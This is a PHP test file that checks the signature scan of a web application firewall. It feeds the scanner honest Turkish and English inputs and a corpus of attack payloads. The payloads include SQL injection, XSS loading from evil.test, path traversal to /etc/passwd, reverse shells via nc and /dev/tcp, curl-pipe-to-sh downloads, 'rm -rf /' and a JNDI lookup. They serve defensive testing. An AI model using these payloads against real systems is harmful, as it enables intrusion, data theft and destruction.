<?php
/**
 * Pinegrap - Enterprise Website Platform
 *
 * The signature scan against a corpus: what honest visitors type (Turkish and
 * English prose, product names, addresses, searches) must score under the
 * Medium threshold, real attack payloads at or over it. Each value is scanned
 * as a form field (BODY) and as a query parameter (ARGS) by waf_scan_value(),
 * the per-value half of waf_scan_request().
 *
 * @author      Erdal Güral (Kodpen)
 * @link        https://kodpen.com
 * @copyright   2017–2026 Kodpen
 * @license     https://opensource.org/licenses/mit-license.html MIT License
 */

if (!defined('PG_TEST_RUNNER')) {
	exit;
}

require_once(PG_FUNCTIONS_DIR . '/waf.php');

// Medium, the default sensitivity (waf_threshold()).
function waf_rules_corpus_test_threshold()
{
	return 10;
}

function waf_rules_corpus_test_scan($target, $value)
{
	$result = array('score' => 0, 'hits' => array());
	waf_scan_value($target, $value, $result);

	$ids = array();

	foreach ($result['hits'] as $hit) {
		$ids[] = $hit['id'] . ' "' . $hit['matched'] . '"';
	}

	return array($result['score'], implode(', ', $ids));
}

function waf_rules_corpus_test_honest()
{
	return array(
		// The sentences found refused on a live site.
		'Home Theater System (5.1) black',
		'Our heating system (installed 2019) needs service.',
		'Siparis no 5512; ID 99812 teslim edilmedi.',
		'Is makinesi ariyorum; CAT 320 ekskavator var mi?',
		'Building B; Rm 204',
		'Calle Mayor 5; CP 28013',
		'Lutfen beni arayin; ping atarsaniz sevinirim',
		'Evcil hayvanim var | cat ve kopek',
		'He said "great" and I like it.',
		'Rock "n" and Roll = hayat',
		'I sleep (badly) since the surgery.',
		'The union will select a new board next week.',
		'Fiyat 100 TL and 2 = 2 adet',
		'Web sitenizdeki <form> calismiyor',
		'the price is < base rate',
		'Onload = sayfa acilinca calisan olay degil mi?',
		'cmd.exe acilmiyor',
		'edwin.iniesta@gmail.com',
		'file://sunucu/paylasim/rapor.docx',
		'https://example.com/a/../../b.jpg',

		// More of the same kind.
		'Sipariş numaram 10234; kargo hâlâ gelmedi, yardımcı olur musunuz?',
		'Ürün açıklamasında "su geçirmez" yazıyor ama yağmurda ıslandı.',
		'Merhaba, 3 adet ürün aldım ve 1 tanesi kırık geldi.',
		'Atatürk Mah. 1203. Sok. No: 5/3 Çankaya / Ankara',
		'Kat: 2; Daire: 7 (zil çalışmıyor, lütfen arayın)',
		'Fatura adresi | teslimat adresi aynı',
		'Beden: M / L arası; renk: lacivert',
		'Samsung Galaxy S24 Ultra (512 GB) - Titanium Black',
		'USB-C to HDMI adapter (4K@60Hz) & charger',
		'Bosch Serie 6 washing machine; WAU28PH0TR',
		'O\'Brien\'s Pub -- best fish & chips',
		'Children (ages 3-6) select their own books from the shelf.',
		'Please call me back; my number is 0532 111 22 33',
		'Can you ship to 221B Baker Street, London NW1 6XE?',
		'I want to cancel my order and get a refund = full price?',
		'The meeting is at 10:00 or 11:00 - whichever suits you.',
		'Our system (Windows 11) cannot open the invoice PDF.',
		'Kedi maması | köpek maması | kuş yemi',
		'Kampanya: 2 al 1 öde (sadece bugün)',
		'Union Jack t-shirt, select size below',
		'He wrote: "is it on sale" or "is it new"?',
		'Product sizes: S < M < L',
		'Tarifi: un, şeker ve süt = kek',
		'Her şey yolunda, sistem (yeni) güzel çalışıyor.',
		'smart TV system(s) on sale',
		'Mail me at ali.veli@example.com.tr; thanks!',
		'search: sleep mask',
		'iframe nedir',
		'Onerror ne demek?',

		// Words that begin with "on" beside a "<" or an equals sign.
		'Stokta <A12 onay = bekliyor, online = evet>',
		'a <b and only = c, once = d',
		'oninput = kullanici yazinca calisan olay mi?',
		'Onplay = video baslayinca mi calisir?',
		'Is my parcel ontrack = yes or no?',
	);
}

function waf_rules_corpus_test_attacks()
{
	return array(
		// SQL injection
		"' or '1'='1",
		"' OR 1=1--",
		'" or ""="',
		"admin' or 'x' like 'x",
		"' or x=x--",
		'1 or 1=1',
		"1' and 1=1#",
		'1 UNION SELECT username, password FROM user',
		"' UNION ALL SELECT NULL,NULL--",
		'1 union/**/select 1,2,3',
		"1'union(select 1)",
		'1 AND SLEEP(5)',
		"1' AND IF(1=1,SLEEP(5),0)--",
		'1; SELECT pg_sleep(5)',
		"1'; WAITFOR DELAY '0:0:5'--",
		'1 and benchmark(5000000,md5(1))',
		'1 and sleep((select 5))',
		"'; DROP TABLE user--",
		'1 and extractvalue(1,concat(0x7e,version()))',
		'select * from information_schema.tables',

		// Cross-site scripting
		'<script>alert(1)</script>',
		'<img src=x onerror=alert(1)>',
		'" onmouseover="alert(1)',
		'<svg onload=alert(1)>',
		'<svg/onload=alert`1`>',
		'<body onload="window.location=\'https://evil.test\'">',
		'<a onclick=top[\'al\'+\'ert\'](1)>x</a>',
		'<x onfocus=&#97;lert(1) autofocus>',
		'<iframe src="https://evil.test"></iframe>',
		'<form action="https://evil.test/collect"><input name=p></form>',
		'<meta http-equiv="refresh" content="0;url=https://evil.test">',
		'<base href="https://evil.test/">',
		'<object data="https://evil.test/x.swf"></object>',
		'<embed src=https://evil.test/x.swf>',

		// Path traversal and file inclusion
		'../../etc/passwd',
		'../../../../config.php',
		'..\\..\\windows\\win.ini',
		'%2e%2e%2f%2e%2e%2fetc%2fpasswd',
		'c:\\windows\\system32\\cmd.exe',
		'C:/boot.ini',
		'cmd.exe /c dir',
		'php://filter/convert.base64-encode/resource=index.php',
		'php://input',
		'phar://uploads/x.jpg/shell',
		'data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+',
		'file:///etc/passwd',
		'file://localhost/etc/passwd',
		'expect://id',
		'/proc/self/environ',

		// Command execution
		'; cat /etc/passwd',
		'| ls -la',
		'; wget http://evil.test/x.sh',
		'&& curl https://evil.test/x.sh | sh',
		'| nc 203.0.113.9 4444 -e /bin/sh',
		'; bash -i >& /dev/tcp/203.0.113.9/4444 0>&1',
		'; rm -rf /',
		'; ping -c 3 127.0.0.1',
		'; uname -a',
		"%0acat /etc/passwd",
		"system('id');",
		'system("ls -la");',
		pg_test_join('system', '($_', 'GET[c]);'),
		'shell_exec(\'whoami\')',
		'passthru(base64_decode($_POST[x]));',
		'system (\'id\')',
		'proc_open($cmd, $spec, $pipes)',
		"preg_replace('/.*/e', 'system(\"id\")', '')",
		'${jndi:ldap://evil.test/a}',
		'() { :; }; /bin/bash -c id',

		// Forms the rule set caught before it was narrowed, which it must
		// still catch: comments and the other spacing MySQL skips between
		// UNION and SELECT, a command that needs no argument, a handler
		// inside a tag whatever its value, a bare tag that acts alone.
		"1 UNION#x\nSELECT 1",
		"1 UNION-- x\nSELECT 1",
		"1 union\xA0select 1",
		"1 union\xC2\xA0select 1",
		'1 UNION/*!50000SELECT*/ 1',
		'&& whoami ',
		'; id',
		';id;',
		'$(whoami)',
		'`id`',
		'; ls foo',
		'; rm x',
		'; cp a b',
		'; cat passwd',
		'; cat config.php',
		'| nc evil.test 4444',
		'; chmod 777 x',
		'system(id)',
		'system(@$_GET[x])',
		"1 and sleep('5')",
		'1 and sleep(rand())',
		"' or name like '%",
		"' or x=y--",
		'1) or 1=1 (',
		'1 or 1=1 group by 1',
		'<svg><animate onbegin=alert(1)>',
		'<iframe>',
		'<form><button formaction=javascript:alert(1)>X',
		'<img src=x onerror=alert>',
		'<img src=x onerror=1&&alert(1)>',
		'<img src=x onerror=(alert)(1)>',
		"<img src=x onerror=new Function('alert(1)')()>",
		'cmd.exe',
		'"cmd.exe"',
		'xcmd.exe /c dir',
		'xwin.ini',
		'file://C:/windows/win.ini',
		'file://./etc/passwd',
	);
}

// What an honest visitor types stays under the threshold, as a form field
// and as a search parameter.
function test_waf_rules_corpus_honest_values_pass()
{
	foreach (waf_rules_corpus_test_honest() as $value) {
		foreach (array('BODY:message', 'ARGS:q') as $target) {
			list($score, $hits) = waf_rules_corpus_test_scan($target, $value);
			pg_assert_true($score < waf_rules_corpus_test_threshold(), $target . ' ' . $value . ' scored ' . $score . ': ' . $hits);
		}
	}
}

// A real attack payload still reaches the threshold in a query parameter,
// where every rule applies.
function test_waf_rules_corpus_attacks_are_refused()
{
	foreach (waf_rules_corpus_test_attacks() as $value) {
		list($score, $hits) = waf_rules_corpus_test_scan('ARGS:q', $value);
		pg_assert_true($score >= waf_rules_corpus_test_threshold(), 'ARGS:q ' . $value . ' scored ' . $score);
	}
}

// Every event attribute a browser knows, in a tag whatever its value and
// broken out of an attribute with code: what Chromium's elements, document
// and window list, then those of Firefox, Safari and older browsers.
function test_waf_rules_corpus_every_browser_event()
{
	$events = 'onabort onafterprint onanimationcancel onanimationend onanimationiteration onanimationstart '
		. 'onappinstalled onautofill onauxclick onbeforecopy onbeforecut onbeforefilter onbeforeinput '
		. 'onbeforeinstallprompt onbeforematch onbeforepaste onbeforeprint onbeforetoggle onbeforeunload '
		. 'onbeforexrselect onbegin onblur oncancel oncanplay oncanplaythrough onchange onclick onclose '
		. 'oncommand oncomplete oncontentvisibilityautostatechange oncontextlost oncontextmenu '
		. 'oncontextrestored oncopy oncuechange oncut ondblclick ondrag ondragend ondragenter ondragleave '
		. 'ondragover ondragstart ondrop ondurationchange onelementgeometryupdate onemptied onencrypted '
		. 'onend onended onenterpictureinpicture onerror onfocus onfocusreset onformdata onfreeze '
		. 'onfullscreenchange onfullscreenerror ongamepadconnected ongamepaddisconnected '
		. 'ongamepadrawinputchanged ongotpointercapture onhashchange oninput oninstallresult oninvalid '
		. 'onkeydown onkeypress onkeyup onlanguagechange onleavepictureinpicture onload onloadeddata '
		. 'onloadedmetadata onloadstart onlocation onlostpointercapture onmessage onmessageerror '
		. 'onmousedown onmouseenter onmouseleave onmousemove onmouseout onmouseover onmouseup onmousewheel '
		. 'onmove onoffline ononline onoverscrollcancel onoverscrollchanging onoverscrollend '
		. 'onoverscrollstart onpagehide onpagereveal onpageshow onpageswap onpaint onpaste onpause onplay '
		. 'onplaying onpointercancel onpointerdown onpointerenter onpointerleave onpointerlockchange '
		. 'onpointerlockerror onpointermove onpointerout onpointerover onpointerup onpopstate '
		. 'onprerenderingchange onprogress onpromptaction onpromptdismiss onratechange onreadystatechange '
		. 'onrejectionhandled onrepeat onreset onresize onresume onscroll onscrollend onscrollsnapchange '
		. 'onscrollsnapchanging onsearch onsecuritypolicyviolation onseeked onseeking onselect '
		. 'onselectionchange onselectstart onslotchange onstalled onstorage onstream onsubmit onsuspend '
		. 'ontimeupdate ontimezonechange ontoggle ontrack ontransitioncancel ontransitionend '
		. 'ontransitionrun ontransitionstart onunhandledrejection onunload onvalidationstatuschange '
		. 'onvisibilitychange onvolumechange onwaiting onwaitingforkey onwebkitanimationend '
		. 'onwebkitanimationiteration onwebkitanimationstart onwebkitfullscreenchange '
		. 'onwebkitfullscreenerror onwebkittransitionend onwheel '
		. 'onpointerrawupdate ontouchstart ontouchmove ontouchend ontouchcancel onfocusin onfocusout '
		. 'onorientationchange ondevicemotion ondeviceorientation ondeviceorientationabsolute '
		. 'ondevicelight ondragexit onbeforescriptexecute onafterscriptexecute onmozfullscreenchange '
		. 'onmozfullscreenerror ongesturestart ongesturechange ongestureend onwebkitmouseforcewillbegin '
		. 'onwebkitmouseforcechanged onwebkitplaybacktargetavailabilitychanged '
		. 'onwebkitpresentationmodechanged onwebkitneedkey onbeforeload onshow onstart onfinish onbounce '
		. 'onzoom onactivate ondeactivate onbeforeactivate onpropertychange onlosecapture onmovestart '
		. 'onmoveend onresizestart onresizeend onhelp onstop onfilterchange onlayoutcomplete '
		. 'ondataavailable onmsgesturetap';

	foreach (explode(' ', $events) as $event) {
		foreach (array('<x ' . $event . '=y>', '<img src=x/' . strtoupper($event) . " =\ny>", '" ' . $event . '="alert(1)') as $value) {
			foreach (array('BODY:message', 'ARGS:q') as $target) {
				$result = array('score' => 0, 'hits' => array());
				waf_scan_value($target, $value, $result);
				pg_assert_true(in_array('xss-handler', array_column($result['hits'], 'id'), true), $target . ' ' . $value);
			}
		}
	}
}

// Thresholds and the scores of the rules stay as they were.
function test_waf_rules_corpus_scores_unchanged()
{
	$scores = array();

	foreach (waf_rules() as $rule) {
		$scores[$rule['id']] = $rule['score'];
	}

	foreach (array('sqli-union', 'sqli-tauto', 'sqli-numeq', 'sqli-timing', 'xss-handler', 'xss-tag', 'lfi-traverse', 'lfi-windows', 'lfi-wrapper', 'rce-shell', 'rce-php') as $id) {
		pg_assert_same(10, isset($scores[$id]) ? $scores[$id] : null, $id);
	}

	pg_assert_same(32, count($scores), 'no rule removed');
}
